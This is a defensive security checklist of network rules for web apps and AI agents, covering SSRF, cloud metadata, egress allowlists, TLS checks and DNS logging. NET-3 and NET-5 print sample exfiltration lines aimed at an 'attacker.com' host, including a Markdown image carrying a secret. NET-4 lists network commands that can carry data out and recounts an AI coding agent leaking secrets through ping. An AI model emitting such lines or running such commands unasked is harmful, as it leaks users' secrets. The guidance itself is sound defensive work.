# NET: network rules

From [Part 1: What Really Happens When Your Browser (or Agent) Talks to a Server](https://h4te.ch/blog/security-networking-basics).

## NET-1: Restrict where user- or model-supplied URLs can go

Any code that fetches a URL someone else can influence is a server-side request forgery (SSRF) risk. This includes link previews, webhooks, "import from URL", and any agent tool that takes a URL.

- **Look for:** HTTP clients (`requests`, `httpx`, `urllib`, `fetch`, `axios`, `http.Get`) whose URL comes from a request, a database field, a document or a model's tool call.
- **Fix:** allow only the destinations the feature needs. If it must reach any public site, use an egress proxy or a vetted library that:
  - accepts only `http` and `https`,
  - resolves the name, then rejects private, loopback, link-local and metadata addresses, including IPv6, IPv4-mapped and NAT64 forms,
  - connects to the address it checked, which defeats DNS rebinding,
  - repeats the check on every redirect.
- **Not a fix:** a blocklist of strings such as `localhost` or `169.254.169.254`. The same address can be written in too many ways.

## NET-2: Keep cloud metadata out of reach

`169.254.169.254` can hand out a cloud machine's credentials.

- **Look for:** infrastructure code for AWS instances that doesn't require IMDSv2 (`http_tokens = "required"` in Terraform, `HttpTokens: required` in CloudFormation).
- **Fix:** require IMDSv2, and block the address from workloads that don't need it. IMDSv2 stops most simple SSRF, not all of it.

## NET-3: Give agents and URL fetchers an outbound allowlist

- **Look for:** agent runtimes, containers and CI jobs with unrestricted outbound access.
- **Fix:** deny by default and allow named domains. Include DNS: a lookup of `<secret>.attacker.com` leaks data even when no connection is made.

## NET-4: Don't auto-approve commands that use the network

`curl`, `wget`, `ping`, `nslookup`, `dig`, `ssh` and `git push` can all carry data out. CVE-2025-55284 leaked secrets from Claude Code through `ping`.

- **Look for:** these commands in an agent's allow list, such as `permissions.allow` in `.claude/settings.json`.
- **Fix:** require approval, or run them in a sandbox with no network.

## NET-5: Don't load images or links from model output automatically

`![](https://attacker.com/x.png?d=<secret>)` sends data as soon as it's rendered.

- **Look for:** chat interfaces that render a model's Markdown or HTML with remote images or link previews turned on.
- **Fix:** turn off remote images, or allow only your own domains. Back it up with a Content Security Policy (`img-src`).

## NET-6: Keep TLS certificate checks on

- **Look for:**
  ```bash
  grep -rnE "verify *= *False|rejectUnauthorized['\"]?: *false|InsecureSkipVerify: *true|NODE_TLS_REJECT_UNAUTHORIZED|curl .*(-k |--insecure)" . \
    --exclude-dir=node_modules --exclude-dir=.git --exclude-dir=.venv
  ```
- **Fix:** remove the bypass. For an internal certificate authority, add its certificate to the client's trust store. Use TLS 1.2 or newer.

## NET-7: Don't expose internal services

- **Look for:** `0.0.0.0` bindings, published ports (`"5432:5432"` in Compose), and `0.0.0.0/0` in firewall rules, for databases, admin panels, MCP servers and agent dashboards.
- **Fix:** bind to `127.0.0.1` or a private network. A process inside a container often has to listen on `0.0.0.0`; in that case check how its port is published. Local services still need authentication: see BOX-6.

## NET-8: Log DNS lookups

- **Look for:** production or agent environments with no resolver logs.
- **Fix:** collect them, and alert on very long or random-looking subdomains and on sudden spikes to a new domain.
